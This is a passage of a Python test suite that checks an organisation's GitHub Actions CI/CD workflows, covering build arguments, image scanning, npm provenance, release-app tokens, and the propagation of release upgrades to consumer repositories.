            self.assertEqual(result.returncode, 0, result.stdout + result.stderr)
            self.assertEqual(output.read_text(), 'args<<__BUILD_ARGS__\nNODE_VERSION=24\nFOO=bar\n__BUILD_ARGS__\n')
            result = collect(None, '')
            self.assertEqual(result.returncode, 0, result.stdout + result.stderr)
            self.assertEqual(output.read_text(), 'args<<__BUILD_ARGS__\n__BUILD_ARGS__\n')
            result = collect(None, '', file=str(Path(tmp) / 'missing'))
            self.assertEqual(result.returncode, 0, result.stdout + result.stderr)
            self.assertIn('::warning::', result.stdout)
            self.assertNotEqual(collect('\n', '').returncode, 0)
            self.assertNotEqual(collect('24', 'not-a-pair').returncode, 0)

    def test_django_ci_passes_the_python_version_build_argument(self):
        # Container dependencies standard: the Dockerfile receives
        # PYTHON_VERSION from .python-version, passed by CI. Both Docker jobs
        # collect it and hand it to their builds.
        text = (ROOT / '.github/workflows/shared-ci-django.yml').read_text()
        self.assertIn('      python-version-file:\n', text)
        self.assertIn('      build-args:\n', text)
        for job in ('test-in-image', 'docker-build'):
            block = text.split(f'\n  {job}:\n', 1)[1].split('\n  gate:\n', 1)[0]
            if job == 'test-in-image':
                block = block.split('\n  docker-build:\n', 1)[0]
            with self.subTest(job=job):
                self.assertLess(block.index('name: Collect build arguments'), block.index('name: Build '))
                self.assertIn('steps.build-args.outputs.args', block)
        self.assertIn('set_args+=(--set "$svc.args.$arg")', text)

        step = text.split('name: Collect build arguments', 1)[1].split('        run: |\n', 1)[1]
        script = '\n'.join(line[10:] for line in step.split('\n\n', 1)[0].splitlines())
        with tempfile.TemporaryDirectory() as tmp:
            version_file = Path(tmp) / '.python-version'
            output = Path(tmp) / 'output'

            def collect(version, build_args):
                if version is not None:
                    version_file.write_text(version)
                output.write_text('')
                return subprocess.run(
                    ['bash', '-c', script],
                    env={'PATH': '/usr/bin:/bin', 'GITHUB_OUTPUT': str(output),
                         'VERSION_FILE': str(version_file) if version is not None else '',
                         'BUILD_ARGS': build_args},
                    capture_output=True, text=True,
                )

            result = collect('3.14\n', 'FOO=bar\n\n')
            self.assertEqual(result.returncode, 0, result.stdout + result.stderr)
            self.assertEqual(output.read_text(), 'args<<__BUILD_ARGS__\nPYTHON_VERSION=3.14\nFOO=bar\n__BUILD_ARGS__\n')
            result = collect(None, '')
            self.assertEqual(result.returncode, 0, result.stdout + result.stderr)
            self.assertEqual(output.read_text(), 'args<<__BUILD_ARGS__\n__BUILD_ARGS__\n')
            self.assertNotEqual(collect('\n', '').returncode, 0)
            self.assertNotEqual(collect('3.14', 'not-a-pair').returncode, 0)

    def test_docker_publish_always_scans_the_image(self):
        # Container dependencies standard, rule 6: CD scans every runtime
        # image and fails on fixable CRITICAL and HIGH findings.
        text = (ROOT / '.github/workflows/shared-cd-docker-publish.yml').read_text()
        self.assertNotIn('if: inputs.trivy-scan', text)
        self.assertIn('severity: CRITICAL,HIGH', text)
        self.assertIn('ignore-unfixed: true', text)
        self.assertLess(text.index('name: Scan image with Trivy'), text.index('name: Push image'))
        self.assertIn('exp:[0-9]', text)

    def test_design_system_container_gets_the_provenance_environment(self):
        # npm publish --provenance runs inside docker run and builds the SLSA
        # statement from these variables (libnpmpublish provenance.js); one
        # left out is empty and npm rejects the bundle with E422.
        text = (ROOT / '.github/workflows/shared-release-design-system.yml').read_text()
        run = text[text.index('docker run --rm'):text.index('--entrypoint sh')]
        forwarded = set(re.findall(r'-e ([A-Z_]+)', run))
        needed = {
            'GITHUB_ACTIONS', 'GITHUB_WORKFLOW_REF', 'GITHUB_REPOSITORY', 'GITHUB_SERVER_URL',
            'GITHUB_EVENT_NAME', 'GITHUB_REPOSITORY_ID', 'GITHUB_REPOSITORY_OWNER_ID', 'GITHUB_REF',
            'GITHUB_SHA', 'RUNNER_ENVIRONMENT', 'GITHUB_RUN_ID', 'GITHUB_RUN_ATTEMPT',
            'ACTIONS_ID_TOKEN_REQUEST_URL', 'ACTIONS_ID_TOKEN_REQUEST_TOKEN',
        }
        self.assertEqual(needed - forwarded, set())

    def test_design_system_releases_from_main_to_public_npm(self):
        # UI libraries are main-only and public: every push to main publishes
        # to npmjs.com with trusted publishing, built and released in the
        # repository's own images, never installed on the runner.
        text = (ROOT / '.github/workflows/shared-release-design-system.yml').read_text()
        self.assertIn('[ "$REF" != "refs/heads/main" ]', text)
        self.assertNotIn('refs/heads/stg', text)
        self.assertNotIn('npm.pkg.github.com', text)
        self.assertNotIn('packages: write', text)
        self.assertNotIn('RELEASE_TOKEN', text)
        self.assertIn('id-token: write', text)
        self.assertIn('ACTIONS_ID_TOKEN_REQUEST_TOKEN', text)
        self.assertNotIn('pnpm install', text)
        self.assertNotIn('actions/setup-node', text)
        self.assertIn('target: ${{ inputs.build-target }}', text)
        self.assertIn('pnpm exec semantic-release', text)
        # main only admits the owner and the lumina-w Apps, so semantic-release
        # pushes with the lumina-w-release App token, never the workflow token.
        self.assertIn('RELEASE_APP_PRIVATE_KEY:', text)
        self.assertIn('GITHUB_TOKEN: ${{ steps.app-token.outputs.token }}', text)
        self.assertNotIn('${{ github.token }}', text)
        # semantic-release would put the App token in the push URL without the
        # x-access-token user; GIT_CREDENTIALS wins over GH_TOKEN and carries it.
        self.assertIn('GIT_CREDENTIALS: x-access-token:${{ steps.app-token.outputs.token }}', text)
        self.assertIn('-e GIT_CREDENTIALS', text)
        # Upgrade PRs add the App key to callers that do not pass it yet.
        propagate = (ROOT / '.github/workflows/propagate-release.yml').read_text()
        self.assertIn('"shared-release-design-system.yml": "RELEASE_APP_PRIVATE_KEY"', propagate)
        config = json.loads((ROOT / 'templates/react-design-system/.releaserc.json').read_text())
        self.assertEqual(config['branches'], ['main'])
        package = json.loads((ROOT / 'templates/react-design-system/package.json').read_text())
        self.assertEqual(package['publishConfig'], {'registry': 'https://registry.npmjs.org/', 'access': 'public'})
        self.assertFalse((ROOT / 'templates/react-design-system/.npmrc').exists())

    def test_main_only_release_writes_the_release_pr_files(self):
        workflow = (ROOT / '.github/workflows/shared-release-main-only.yml').read_text()
        block = workflow.split('id: files', 1)[1].split('run: |\n', 1)[1]
        lines = []
        for line in block.splitlines():
            if line.strip() and not line.startswith(' ' * 10):
                break
            lines.append(line[10:])
        code = '\n'.join(lines)
        with tempfile.TemporaryDirectory() as work:
            work = Path(work)
            (work / 'notes.md').write_text('### Added\n\n- feat(ci): add input (#9)\n')
            (work / 'CHANGELOG.md').write_text(
                '# Changelog\n\n## Unreleased\n\n- hand note\n\n## 1.0.0 (2026-01-01)\n\n- old\n')
            (work / 'package.json').write_text('{"name": "a", "version": "1.0.0"}\n')
            (work / 'package-lock.json').write_text(
                '{"name": "a", "version": "1.0.0", "packages": {"": {"version": "1.0.0"}}}\n')
            env = {'TAG': 'v1.1.0', 'NOTES': str(work / 'notes.md'), 'CHANGELOG': 'CHANGELOG.md',
                   'VERSION_FILE': 'package.json', 'GITHUB_OUTPUT': str(work / 'out'),
                   'PATH': '/usr/bin:/bin'}
            subprocess.run(['python3', '-c', code], cwd=work, env=env, check=True)
            changelog = (work / 'CHANGELOG.md').read_text()
            self.assertNotIn('## Unreleased', changelog)
            self.assertRegex(changelog, r'## 1\.1\.0 \(\d{4}-\d{2}-\d{2}\)\n\n- hand note\n\n### Added\n\n- feat')
            self.assertLess(changelog.index('## 1.1.0'), changelog.index('## 1.0.0'))
            lock = json.loads((work / 'package-lock.json').read_text())
            self.assertEqual(lock['version'], '1.1.0')
            self.assertEqual(lock['packages']['']['version'], '1.1.0')
            self.assertEqual(json.loads((work / 'package.json').read_text())['version'], '1.1.0')
            self.assertIn('changed=CHANGELOG.md package.json package-lock.json', (work / 'out').read_text())

    def _propagate_functions(self):
        workflow = (ROOT / '.github/workflows/propagate-release.yml').read_text()
        block = workflow.split('id: propagate', 1)[1].split('run: |\n', 1)[1]
        lines = []
        for line in block.splitlines():
            if line.strip() and not line.startswith(' ' * 10):
                break
            lines.append(line[10:])
        code = {'__name__': 'propagate_release'}
        exec('\n'.join(lines), code)
        return code

    def test_propagate_release_refreshes_the_verbatim_copies(self):
        import base64
        code = self._propagate_functions()
        enc = lambda text: {'content': base64.b64encode(text.encode()).decode(), 'sha': 'x'}
        caller = 'jobs:\n  t:\n    uses: lumina-w/engineering-standards/.github/workflows/shared-pr-title.yml@v1.8.0\n'
        def fake(files):
            def gh(*args, data=None, check=True):
                path = args[0]
                if path.startswith('repos/lumina-w/engineering-standards/contents/claude-hooks/settings.json'):
                    return enc((ROOT / 'claude-hooks/settings.json').read_text())
                if path.startswith('repos/lumina-w/engineering-standards/contents/'):
                    return enc('new ' + path.split('/contents/')[1].split('?')[0])
                if path.endswith('/branches/dev'):
                    return None
                if path.endswith('/contents/.github/workflows?ref=main'):
                    return [{'name': 'ci.yml', 'path': '.github/workflows/ci.yml'}]
                key = path.split('/contents/', 1)[1].split('?')[0] if '/contents/' in path else path
                return enc(files[key]) if key in files else None
            return gh
        preset = '"github>lumina-w/engineering-standards//configs/renovate/default.json'
        pinned = {'renovate.json': f'{{"extends": [{preset}#v1.8.0"]}}'}
        # A consumer also gets the committed Claude Code hooks: every vendored file,
        # their README and the settings that register them.
        hooks = len(code['VENDORED']) + 2
        cases = (
            ({'.github/workflows/ci.yml': caller}, 3 + hooks),
            ({'.github/workflows/ci.yml': caller, '.claude/shared-git-flow.md': 'old'}, 4 + hooks),
            ({'.github/workflows/ci.yml': caller, '.agents/agent-standard.md': 'new docs/agent-standard.md'},
             2 + hooks),
            ({'.github/workflows/ci.yml': caller, 'renovate.json': f'{{"extends": [{preset}"]}}'}, 3 + hooks),
            ({'.github/workflows/ci.yml': caller, 'renovate.json': f'{{"extends": [{preset}#v2.0.0"]}}'},
             2 + hooks),
            ({'.github/workflows/ci.yml': caller, **pinned, '.github/dependabot.yml': 'x'}, 4 + hooks),
            ({'.github/workflows/ci.yml': 'jobs: {}\n'}, 0),
        )
        for files, expected in cases:
            with self.subTest(files=sorted(files)):
                code['gh'] = fake(files)
                result = code['propagate']('repo', 'v1.9.0', 'lumina-w', 'lumina-w/engineering-standards',
                                           '', '', False, True)
                self.assertEqual(result['files'], expected)

    def test_propagate_release_pins_the_renovate_preset_forward_only(self):
        pin = self._propagate_functions()['pin_preset']
        preset = '"github>lumina-w/engineering-standards//configs/renovate/default.json'
        self.assertEqual(pin(f'[{preset}"]', 'v1.11.0'), f'[{preset}#v1.11.0"]')
        self.assertEqual(pin(f'[{preset}#v1.10.0"]', 'v1.11.0'), f'[{preset}#v1.11.0"]')
        self.assertEqual(pin(f'[{preset}#v2.0.0"]', 'v1.11.0'), f'[{preset}#v2.0.0"]')
        self.assertEqual(pin('["github>other/preset"]', 'v1.11.0'), '["github>other/preset"]')

    def test_propagate_release_moves_the_devcontainer_standards_ref_forward(self):
        pin = self._propagate_functions()['pin_standards_ref']
        line = 'STANDARDS_REF="${STANDARDS_REF:-%s}"\n'
        self.assertEqual(pin(line % 'v0.31.0', 'v1.11.0'), line % 'v1.11.0')
        self.assertEqual(pin(line % 'v2.0.0', 'v1.11.0'), line % 'v2.0.0')
        self.assertEqual(pin('echo x\n', 'v1.11.0'), 'echo x\n')

    def test_propagate_release_keeps_one_adoption_issue_per_repo(self):
        code = self._propagate_functions()
        legacy = code['adoption_sections']('Adopt engineering-standards v1.4.0',
                                           'intro\n\n## Adoption\n\n1. Recopy x.\n\n## Scope\n\n- y\n')
        self.assertEqual(legacy, {'v1.4.0': '1. Recopy x.'})
        body = code['adoption_body']('lumina-w/engineering-standards',
                                     {'v1.10.0': '1. B.', 'v1.4.0': '1. Recopy x.'}, 'dev', False)
        self.assertLess(body.index('### [v1.4.0]'), body.index('### [v1.10.0]'))
        self.assertIn('no dev agent caller', body)
        again = code['adoption_sections']('Adopt engineering-standards', body)
        self.assertEqual(again, {'v1.4.0': '1. Recopy x.', 'v1.10.0': '1. B.'})
        self.assertEqual(code['adoption_sections']('Unrelated', 'x'), {})
        fold = code['needs_folding']
        self.assertFalse(fold([]))
        self.assertFalse(fold([{'title': 'Adopt engineering-standards'}]))
        self.assertTrue(fold([{'title': 'Adopt engineering-standards v1.4.0'}]))
        self.assertTrue(fold([{'title': 'Adopt engineering-standards'}, {'title': 'Adopt engineering-standards'}]))

    def test_propagate_release_migrates_callers_to_the_v1_secrets(self):
        functions = self._propagate_functions()
        migrate = functions['migrate_v1']
        caller = (
            'jobs:\n'
            '  commitlint:\n'
            '    uses: lumina-w/engineering-standards/.github/workflows/shared-commitlint.yml@v1.0.1\n'
            '    secrets:\n'
            '      DEV_STANDARDS_DEPLOY_KEY: ${{ secrets.DEV_STANDARDS_DEPLOY_KEY }}\n'
            '  promote:\n'
            '    uses: lumina-w/engineering-standards/.github/workflows/shared-promote-dev-to-stg.yml@v1.0.1\n'
            '    secrets:\n'
            '      PROMOTE_TOKEN: ${{ secrets.PROMOTE_TOKEN }}\n'
            '  release:\n'
            '    uses: lumina-w/engineering-standards/.github/workflows/shared-release-main-only.yml@v1.0.1\n'
            '    with:\n'
            '      move-major-tag: true\n'
            '  automerge:\n'
            '    uses: lumina-w/engineering-standards/.github/workflows/automerge-dev.yml@v1.0.1\n'
            '    secrets: inherit\n'
            '  agent:\n'
            '    uses: lumina-w/agents/.github/workflows/dev-agent.yml@v5\n'
            '    secrets:\n'
            '      PROMOTE_TOKEN: ${{ secrets.PROMOTE_TOKEN }}\n')
        result = migrate(caller)
        jobs = __import__('yaml').safe_load(result)['jobs']
        self.assertNotIn('secrets', jobs['commitlint'])
        self.assertEqual(jobs['promote']['secrets'], {'AUTOMERGE_APP_PRIVATE_KEY': '${{ secrets.AUTOMERGE_APP_PRIVATE_KEY }}'})
        self.assertEqual(jobs['release']['secrets'], {'RELEASE_APP_PRIVATE_KEY': '${{ secrets.RELEASE_APP_PRIVATE_KEY }}'})
        self.assertEqual(jobs['release']['with'], {'move-major-tag': True})
        self.assertEqual(jobs['automerge']['secrets'], 'inherit')
        self.assertEqual(jobs['agent']['secrets'], {'PROMOTE_TOKEN': '${{ secrets.PROMOTE_TOKEN }}'})
        self.assertEqual(migrate(result), result)
        self.assertEqual(functions['lowest_major'](caller.replace('@v1.0.1', '@v0.36.0', 1)), 0)
        self.assertEqual(functions['lowest_major'](caller), 1)

    def test_propagate_release_upgrades_refs_without_downgrading(self):
        upgrade = self._propagate_functions()['upgrade']
        text = (
            'uses: lumina-w/engineering-standards/.github/workflows/shared-pr-title.yml@v0.14.0\n'
            'uses: lumina-w/engineering-standards/.github/workflows/automerge-main.yml@8fc322d327bf9bd90b451a62b12b68bce7ecebd3\n'
            'uses: lumina-w/engineering-standards/.github/actions/start-postgres@v0.20.0\n'
            'uses: lumina-w/agents/.github/workflows/dev-agent.yml@v4\n')
        result = upgrade(text, 'v0.18.0')
        self.assertIn('shared-pr-title.yml@v0.18.0', result)
        self.assertIn('automerge-main.yml@v0.18.0', result)
        self.assertIn('start-postgres@v0.20.0', result)
        self.assertIn('dev-agent.yml@v4', result)
        self.assertEqual(upgrade(result, 'v0.18.0'), result)

    def test_python_audit_can_read_uv_lock(self):
        workflow = (ROOT / '.github/workflows/shared-security-audit-python.yml').read_text()
        self.assertIn('uv-lock:', workflow)
        self.assertIn('if: inputs.uv-lock', workflow)
        self.assertIn('uv export --frozen --all-groups --no-emit-project --format requirements-txt', workflow)
        self.assertIn('--no-deps --disable-pip --strict', workflow)
        self.assertIn('pip-audit --requirement "$REQUIREMENTS_FILE" --strict --progress-spinner off', workflow)

    def test_python_audit_ignores_only_named_advisories(self):
        workflow = (ROOT / '.github/workflows/shared-security-audit-python.yml').read_text()
        self.assertIn('pip-audit-ignore-vulns:', workflow)
        # The ids reach the shell through env and are validated one by one.
        self.assertIn('IGNORE_VULNS: ${{ inputs.pip-audit-ignore-vulns }}', workflow)
        self.assertIn('^(CVE|GHSA|PYSEC)-[A-Za-z0-9-]+$', workflow)
        self.assertEqual(workflow.count('--progress-spinner off "${ignore[@]}"'), 2)

    def test_dast_refuses_active_scan_without_non_production(self):
        workflow = (ROOT / '.github/workflows/shared-dast-zap.yml').read_text()
        self.assertIn('non-production:', workflow)
        self.assertIn('[[ "$NON_PRODUCTION" == "true" ]]', workflow)
        self.assertIn("if: inputs.mode == 'full'", workflow)
        # Third-party actions are pinned by commit, not by a movable tag.
        for action in ('zaproxy/action-baseline@', 'zaproxy/action-full-scan@'):
            ref = workflow.split(action, 1)[1].split()[0]
            self.assertRegex(ref, r'^[0-9a-f]{40}$', action)
        # The bypass secret reaches the scan only through env and validation.
        self.assertNotIn('${{ secrets.DAST_BYPASS_HEADER }}\n          run', workflow)
        self.assertIn('BYPASS: ${{ secrets.DAST_BYPASS_HEADER }}', workflow)

    def test_standards_clones_need_no_ssh_key(self):
        for name in ('shared-commitlint.yml', 'shared-pr-title.yml', 'shared-validate-pr-base.yml'):
            workflow = (ROOT / '.github/workflows' / name).read_text()
            self.assertNotIn('git@github.com:lumina-w/', workflow, name)
            self.assertIn('https://github.com/lumina-w/engineering-standards.git', workflow, name)
        validate = (ROOT / '.github/workflows/shared-validate-pr-base.yml').read_text()
        self.assertNotIn('ssh-agent', validate)

    def test_repo_sync_uses_its_app_token(self):
        workflow = (ROOT / '.github/workflows/repo-sync.yml').read_text()
        self.assertIn('actions/create-github-app-token@', workflow)
        self.assertIn('client-id: ${{ vars.REPO_SYNC_APP_CLIENT_ID }}', workflow)
        self.assertIn('private-key: ${{ secrets.REPO_SYNC_APP_PRIVATE_KEY }}', workflow)
        self.assertIn('GH_TOKEN: ${{ steps.app.outputs.token }}', workflow)
        self.assertNotIn('BRANCH_PROTECTION_TOKEN', workflow)

    def test_owner_reviews_workflow_changes(self):
        flow = json.loads((ROOT / 'rules/flow.json').read_text())
        main_only = json.loads((ROOT / 'rules/main-only.json').read_text())
        for cfg in (flow['branches']['dev'], main_only):
            self.assertTrue(cfg['require_code_owner_reviews'])
            self.assertEqual(cfg['pull_request_bypass_apps'], ['lumina-w-release'])
        for branch in ('stg', 'main'):
            self.assertNotIn('pull_request_bypass_apps', flow['branches'][branch])
        template = (ROOT / 'templates/codeowners/CODEOWNERS').read_text()
        self.assertIn('/.github/workflows/ @wavival', template)
        self.assertEqual((ROOT / '.github/CODEOWNERS').read_text(), template)
        sync = (ROOT / '.github/workflows/repo-sync.yml').read_text()
        self.assertIn('def owns_workflows(repo, branch):', sync)
        self.assertIn('"require_code_owner_reviews"] = True', sync)
        self.assertIn('bypass_pull_request_allowances', sync)
        for name in ('automerge-dev.yml', 'automerge-main.yml'):
            workflow = (ROOT / '.github/workflows' / name).read_text()
            self.assertIn("github.event.pull_request.user.login != 'lumina-w-release[bot]'", workflow)

    def test_automerge_and_promotion_use_the_automerge_app(self):
        for name in ('automerge-dev.yml', 'automerge-main.yml', 'shared-promote-dev-to-stg.yml'):
            with self.subTest(workflow=name):
                workflow = (ROOT / '.github/workflows' / name).read_text()
                self.assertIn('client-id: ${{ vars.AUTOMERGE_APP_CLIENT_ID }}', workflow)
                self.assertIn('private-key: ${{ secrets.AUTOMERGE_APP_PRIVATE_KEY }}', workflow)
                self.assertIn('repositories: ${{ github.event.repository.name }}', workflow)
                self.assertIn('GH_TOKEN: ${{ steps.app.outputs.token }}', workflow)
                self.assertRegex(workflow, r'      AUTOMERGE_APP_PRIVATE_KEY:\n(        description: .*\n)?        required: true\n')

    def test_no_workflow_uses_a_personal_token(self):
        for path in sorted((ROOT / '.github/workflows').glob('*.yml')):
            with self.subTest(workflow=path.name):
                workflow = path.read_text()
                self.assertNotIn('secrets.PROMOTE_TOKEN', workflow)
                self.assertNotIn('secrets.BRANCH_PROTECTION_TOKEN', workflow)
                self.assertNotRegex(workflow, r'\n      (PROMOTE_TOKEN|BRANCH_PROTECTION_TOKEN|DEV_STANDARDS_DEPLOY_KEY):\n')
        own = (ROOT / '.github/workflows/automerge.yml').read_text()
        self.assertIn('AUTOMERGE_APP_PRIVATE_KEY: ${{ secrets.AUTOMERGE_APP_PRIVATE_KEY }}', own)

    def test_release_main_only_tags_with_the_release_app(self):
        workflow = (ROOT / '.github/workflows/shared-release-main-only.yml').read_text()
        self.assertRegex(workflow, r'      RELEASE_APP_PRIVATE_KEY:\n        description: .*\n        required: true\n')
        publish = workflow[workflow.index('- name: Create the tag and the release'):]
        self.assertLess(workflow.index('- name: Get a release app token'), workflow.index('- name: Create the tag and the release'))
        self.assertIn('GH_TOKEN: ${{ steps.app-token.outputs.token }}', publish.split('- name:')[1])

    def test_release_applies_repo_sync_only_when_the_policy_changes(self):
        release = (ROOT / '.github/workflows/release.yml').read_text()
        self.assertIn('git diff --quiet "$previous" "$TAG" --', release)
        for path in ('rules/flow.json', 'rules/main-only.json', 'rules/repo-metadata.json', '.github/repo-sync.config.yml', '.github/workflows/repo-sync.yml'):
            self.assertIn(path, release)
        self.assertIn('[ "$EVENT" != workflow_dispatch ]', release)
        self.assertIn('gh workflow run repo-sync.yml --ref "$TAG" -f dry_run=false -f scope="$scope"', release)
        metadata_only = release.split('scope=all', 1)[1].split('scope=metadata', 1)[0]
        self.assertNotIn('rules/repo-metadata.json', metadata_only)
        for path in ('rules/flow.json', 'rules/main-only.json', '.github/repo-sync.config.yml', '.github/workflows/repo-sync.yml'):
            self.assertIn(path, metadata_only)

    def test_repo_sync_spends_little_api_quota(self):
        workflow = (ROOT / '.github/workflows/repo-sync.yml').read_text()
        self.assertNotIn('\n  push:', workflow)
        self.assertIn('options: [all, metadata]', workflow)
        self.assertIn('if METADATA_ONLY:', workflow)
        self.assertIn('If-None-Match', workflow)
        self.assertIn('def wait_for_quota():', workflow)
        self.assertIn('git/blobs/{entry', workflow)
        self.assertIn('key: repo-sync-api-${{ github.run_id }}', workflow)
        self.assertRegex(workflow, r'actions/cache/(restore|save)@[0-9a-f]{40}')

    def test_devcontainer_installs_the_hooks_inside_the_repo(self):
        script = ROOT / 'templates/devcontainer/install-standards.sh'
        subprocess.run(['bash', '-n', str(script)], check=True)
        text = script.read_text()
        self.assertRegex(text, r'STANDARDS_REF="\$\{STANDARDS_REF:-v\d+\.\d+\.\d+\}"')
        self.assertIn('.lumina/engineering-standards', text)
        self.assertIn('setup.sh" --claude', text)
        with tempfile.TemporaryDirectory() as tmp:
            src, consumer = Path(tmp) / 'src', Path(tmp) / 'consumer'
            subprocess.run(['git', 'clone', '-q', str(ROOT), str(src)], check=True)
            subprocess.run(['git', '-C', str(src), 'tag', 'v9.9.9'], check=True)
            consumer.mkdir()
            git = ['git', '-C', str(consumer), '-c', 'user.name=t', '-c', 'user.email=t@t']
            subprocess.run(git + ['init', '-q', '-b', 'feature/x'], check=True)
            (consumer / '.gitignore').write_text('.lumina/\n')
            env = dict(os.environ, STANDARDS_REF='v9.9.9', STANDARDS_URL=f'file://{src}')
            for _ in range(2):
                subprocess.run(['bash', str(script)], cwd=consumer, env=env, check=True, capture_output=True)
            hook = consumer / '.git/hooks/commit-msg'
            self.assertTrue(hook.is_symlink())
            self.assertFalse(os.path.isabs(os.readlink(hook)))
            message = consumer / 'msg'
            message.write_text('bad message\n')
            self.assertNotEqual(subprocess.run([str(hook), str(message)], capture_output=True).returncode, 0)

    def test_propagate_release_asks_wavival_coding_config_to_sync(self):
        workflow = (ROOT / '.github/workflows/propagate-release.yml').read_text()
        step = workflow.split('- name: Ask wavival-coding-config to sync the global instructions', 1)[1]
        self.assertNotIn('repos/$OWNER/wavival-coding-config/dispatches', step)
        self.assertIn('gh api "repos/$repo/dispatches"', step)
        self.assertIn('PERSONAL_GH_TOKEN: ${{ steps.personal-token.outputs.token }}', step)
        self.assertIn('GH_TOKEN=$PERSONAL_GH_TOKEN', step)
        self.assertIn('event_type=engineering-standards-release', step)
        self.assertIn("!inputs.dry-run", step)
        # The script resolves the repo from the config: run it with a stub gh.
        script = step.split('run: |\n', 1)[1]
        script = '\n'.join(line[10:] for line in script.splitlines())
        if not shutil.which('yq'):
            self.skipTest('yq is not installed')
        with tempfile.TemporaryDirectory() as tmp:
            stub = Path(tmp) / 'gh'
            stub.write_text('#!/bin/sh\necho "$GH_TOKEN $*" > "$GH_LOG"\n')
            stub.chmod(0o755)
            log = Path(tmp) / 'log'
            env = dict(os.environ, PATH=f'{tmp}:{os.environ["PATH"]}', GH_LOG=str(log), GH_TOKEN='org',
                       PERSONAL_GH_TOKEN='personal', OWNER='lumina-w', TAG='v9.9.9')
            subprocess.run(['bash', '-c', script], cwd=ROOT, env=env, check=True)
            self.assertTrue(log.read_text().startswith('personal api repos/wavival/wavival-coding-config/dispatches '))
            env['PERSONAL_GH_TOKEN'] = ''
            self.assertNotEqual(subprocess.run(['bash', '-c', script], cwd=ROOT, env=env,
                                               capture_output=True).returncode, 0)

    def test_propagate_release_supersedes_only_older_upgrade_branches(self):
        functions = self._propagate_functions()
        superseded, branch_name = functions['superseded'], functions['branch_name']
        self.assertEqual(branch_name('v0.19.2'), 'chore/engineering-standards-v0-19-2')
        branches = [
            'chore/engineering-standards-v0-18-0',
            'chore/engineering-standards-v0-19-2',
            'chore/engineering-standards-v0-20-0',
            'chore/engineering-standards-next',
            'feature/engineering-standards-v0-1-0',
        ]
        self.assertEqual(superseded(branches, 'v0.19.2'), ['chore/engineering-standards-v0-18-0'])
        self.assertEqual(superseded(branches, 'v0.17.0'), [])

    def test_propagate_release_reads_the_changelog_and_repo_list(self):
        functions = self._propagate_functions()
        section, repo_list = functions['section'], functions['repo_list']
        changelog = (
            '# Changelog\n\n## 0.18.0 (2026-12-05)\n\n- BREAKING: x changes.\n\n'
            '### Adoption\n\nSet `test-image-target: dev` where the repo has a dev stage.\n\n'
            '## 0.17.2 (2026-12-05)\n\n- y\n')
        notes, adoption, breaking = section(changelog, 'v0.18.0')
        self.assertTrue(breaking)
        self.assertEqual(adoption, 'Set `test-image-target: dev` where the repo has a dev stage.')
        self.assertNotIn('0.17.2', notes)
        self.assertEqual(section(changelog, 'v0.17.2')[1:], ('', False))
        self.assertEqual(section(changelog, 'v9.9.9'), ('', '', False))
        config = (ROOT / '.github/repo-sync.config.yml').read_text()
        repos = repo_list(config, '')
        self.assertIn('mikairo-back', repos)
        self.assertIn('w-ui', repos)
        self.assertNotIn('dev', repos)
        self.assertEqual(repo_list(config, 'w-ui, okroot'), ['okroot', 'w-ui'])

    def test_personal_repos_are_owner_name_with_one_owner(self):
        lists, current = {}, None
        for line in (ROOT / '.github/repo-sync.config.yml').read_text().splitlines():
            if line and not line.startswith((' ', '#')):
                current = line.rstrip(':')
                lists.setdefault(current, [])
            elif current and line.startswith('  - '):
                lists[current].append(line[4:].strip())
        personal = lists['personal_repos']
        self.assertEqual(personal, ['wavival/wavival.dev', 'wavival/nullbreach', 'wavival/wavival-os'])
        for repo in personal:
            with self.subTest(repo=repo):
                self.assertRegex(repo, r'^[^/]+/[^/]+$')
        personal_main_only = [repo for repo in lists['main_only_repos'] if '/' in repo]
        self.assertEqual(personal_main_only, ['wavival/wavival-coding-config'])
        self.assertEqual({repo.split('/')[0] for repo in personal + personal_main_only}, {'wavival'})
        self.assertFalse(set(personal) & (set(lists['repos']) | set(lists['main_only_repos'])))

    def test_release_workflows_route_personal_repos_to_their_own_token(self):
        config = (ROOT / '.github/repo-sync.config.yml').read_text()
        for functions in (self._propagate_functions(), self._merge_upgrade_functions()):
            full_name, token_env, repo_list = functions['full_name'], functions['token_env'], functions['repo_list']
            self.assertEqual(full_name('okroot-back', 'lumina-w'), 'lumina-w/okroot-back')
            self.assertEqual(full_name('wavival/nullbreach', 'lumina-w'), 'wavival/nullbreach')
            self.assertIn('wavival/wavival.dev', repo_list(config, ''))
            self.assertIn('wavival/wavival-coding-config', repo_list(config, ''))
            self.assertEqual(repo_list(config, 'wavival/nullbreach'), ['wavival/nullbreach'])
            saved = dict(os.environ)
            try:
                os.environ['OWNER'] = 'lumina-w'
                os.environ.pop('PERSONAL_GH_TOKEN', None)
                self.assertIsNone(token_env('lumina-w/okroot-back'))
                with self.assertRaises(RuntimeError):
                    token_env('wavival/nullbreach')
                os.environ['PERSONAL_GH_TOKEN'] = 'personal'
                self.assertEqual(token_env('wavival/nullbreach')['GH_TOKEN'], 'personal')
            finally:
                os.environ.clear()
                os.environ.update(saved)

    def test_release_workflows_mint_the_personal_token_for_personal_main_only_repos(self):
        expr = ('(.personal_repos // []) + (.main_only_repos // []) | map(select(test("/"))) | .[0] // ""')
        for name in ('propagate-release.yml', 'merge-release-upgrades.yml'):
            with self.subTest(workflow=name):
                self.assertIn(expr, (ROOT / '.github/workflows' / name).read_text())
        if shutil.which('yq'):
            with tempfile.TemporaryDirectory() as tmp:
                config = Path(tmp) / 'c.yml'
                config.write_text('main_only_repos:\n  - agents\n  - wavival/wavival-coding-config\n')
                out = subprocess.run(['yq', '-r', expr, str(config)], capture_output=True, text=True, check=True)
                self.assertEqual(out.stdout.strip(), 'wavival/wavival-coding-config')

    def test_repo_sync_accepts_personal_main_only_repos(self):
        workflow = (ROOT / '.github/workflows/repo-sync.yml').read_text()
        step = workflow.split('- name: Resolve target repos', 1)[1].split('\n      - name: ', 1)[0]
        self.assertIn('main_only_repos entries must be name or owner/name', step)
        self.assertIn('"$RUNNER_TEMP/personal-repos.json" "$RUNNER_TEMP/main-only-repos.json"', step)
        self.assertIn('select(contains("/"))', step)

    def test_repo_sync_handles_personal_repos(self):
        workflow = (ROOT / '.github/workflows/repo-sync.yml').read_text()
        self.assertIn('owner: ${{ steps.repos.outputs.personal_owner }}', workflow)
        self.assertIn("if: steps.repos.outputs.personal_owner != ''", workflow)
        self.assertIn('if is_personal(repo):\n                  return {"repo": repo, "branch": "(metadata)", "action": "skipped (personal account', workflow)
        step = workflow.split('- name: Copy the shared secrets and variables to the personal repos', 1)[1]
        step = step.split('\n      - name: ', 1)[0]
        self.assertIn("steps.personal-app.outcome == 'success'", step)
